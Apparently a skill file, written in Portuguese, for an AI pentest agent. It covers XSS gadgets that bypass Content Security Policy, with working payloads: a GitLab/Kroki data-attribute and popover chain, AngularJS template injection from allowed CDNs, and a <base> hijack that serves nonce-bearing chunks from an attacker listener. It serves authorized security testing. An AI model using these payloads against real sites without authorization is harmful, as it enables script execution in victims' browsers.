---
title: XSS — Gadgets para bypass de CSP
tags: [xss, csp, gadget, angular, data-attribute, innerhtml, base, strict-dynamic]
upstream: hexbrainai.com (HackerOne #986386 HackerOne/Wistia, #1731349 GitLab/Kroki, #1481207 GitLab/Notes, #299728 HackerOne)
---

# XSS — gadgets para bypass de CSP

> `xss-csp-bypass` cobre as rotas **de política** (`unsafe-inline`, `unsafe-eval`,
> nonce, whitelist/JSONP). Esta skill cobre os **gadgets**: código já presente na
> página (ou num domínio permitido) que transforma seu HTML em execução.

## Quando usar

- Você já tem HTML injection e a CSP bloqueia `<script>` inline.
- `xss-csp-bypass` não deu rota (sem `unsafe-*`, nonce forte, whitelist sem
  JSONP).
- A página usa bibliotecas (Angular, jQuery, Bootstrap) ou carrega de CDNs
  permitidos.

## 1. Gadgets `data-*` que viram HTML

Procure código que lê `data-*` e joga em `$(...).html()` / `innerHTML` / `eval`:

- `data-diff-for-path` (GitLab `single_file_diff.js`):
  `axios.get(path).then(({data}) => this.content = $(data.html))`. Aponte para um
  JSON seu (`{"html":"<script>alert(93471)</script>"}`) → executa.
- `data-content`/`data-title` com `data-html=true` (Bootstrap popover).
- `data-original` (GitLab ReferenceRedactor) → HTML direto
  (`xss-renderizadores-texto`).

### Fluxo GitLab/Kroki (sem `class`)

Injete `data-diff-for-path`, sobreponha a página com `style` e `data-triggers=click`
para o elemento "chevron" cobrir tudo; dois cliques disparam o carregamento do
JSON → XSS:

```html
<pre lang='/" data-diff-for-path=/root/proj/-/snippets/9/raw/main/aaa.json '><code lang="wavedrom">csp</code></pre>
<pre lang='/" id=stage1 style="position:absolute;width:10000px;height:10000px;z-index:10000;" data-triggers="click" data-toggle=popover data-html=true data-title="aaa&lt;style&gt;#stage1{pointer-events:none}svg.chevron-right{position:absolute;width:10000px;height:10000px;z-index:10001;}&lt;/style&gt;bbb" data-content=ggg '><code lang="wavedrom">bypass</code></pre>
```

## 2. AngularJS a partir de um domínio permitido

Se a CSP permite um host que hospeda Angular (ex.: `*.cloudflare.com`,
`ajax.googleapis.com`), carregue-o e use template injection:

```html
<script src="//code.angularjs.org/1.8.0/angular.js"></script>
<div ng-app>
  <img src="/" ng-on-error="$event.srcElement.ownerDocument.defaultView.alert($event.srcElement.ownerDocument.domain)">
</div>
```

Variações:

- `{{constructor.constructor('alert(93471)')()}}`
- `ng-app ng-csp` para desabilitar o CSP interno do Angular.
- `ng-on-error` dispara sozinho (imagem quebrada) — ótimo sem interação.

## 3. `<base>` + chunk relativo com nonce

Quando a CSP bloqueia inline mas **não** define `base-uri`, injete `<base>` para
carregar os **chunks relativos da própria app** do seu domínio. Esses `<script>`
já têm o `nonce` da página, então a CSP os aceita:

1. Injete `<base href=https://LISTENER>` (ver `xss-dangling-markup-e-base`).
2. Veja no DevTools quais chunks falharam (`/assets/webpack/hello.*.chunk.js`).
3. Hospede no seu domínio o mesmo caminho contendo `alert(93471)`.
4. Recarregue: o chunk vem do seu servidor, com o `nonce` legítimo → bypass.

## 4. PP → `innerHTML` → gadget

Se `xss-prototype-pollution` permitir setar `innerHTML`, injete o gadget Angular
da seção 2 mesmo sem `<script>` inline.

## 5. `strict-dynamic` (quando não há gadget)

`'strict-dynamic'` faz o navegador **ignorar whitelists** e confiar só em scripts
carregados por script confiável. Com nonce forte + `strict-dynamic`:

- não há bypass por whitelist/JSONP;
- `innerHTML` não executa `<script>`;
- ainda pode haver **dangling markup** (vazamento) — ver
  `xss-dangling-markup-e-base`.

Registre a limitação: CSP forte + HTML injection sem script = impacto limitado.

## Evidência mínima (`record_finding`)

- `evidence`: header CSP literal + o gadget (código da lib/`data-*`) + payload.
- `control_evidence`: o mesmo HTML sem o gadget (bloqueado), se possível.
- `impact`: qual script/gadget executa e em qual origem.

## Cobertura (`record_coverage`)

- `csp-header` — política lida (diretivas relevantes).
- `gadget-data` — algum `data-*` → `innerHTML`/`eval`?
- `gadget-lib` — Angular/jQuery/Bootstrap de host permitido?
- `base-chunk` — `base-uri` ausente e chunk com nonce?

## Falsos positivos e kill signals

- `data-*` presente mas a lib usa `textContent`/atributo seguro.
- Angular carregado mas template CSP do Angular ativo (`ng-csp`) sem bypass.
- `base-uri 'self'`/`'none'` → injeção de `<base>` não desvia recursos.
- `strict-dynamic` + nonce forte e sem gadget `data-*` → sem execução.
- `Content-Security-Policy-Report-Only` **não bloqueia** (ver `xss-csp-bypass`).

## Orçamento e parada

- Procure gadgets antes de tentar quebrar a política: 1 leitura de JS costuma
  achar `data-*`→`innerHTML`.
- Teste a rota mais provável (data-* → lib permitida → base+chunk) e pare quando
  confirmar ou esgotar.
- Se a CSP é `strict-dynamic` + nonce e não há gadget, registre e volte para
  `xss-exfiltracao-e-impacto` (dangling markup).
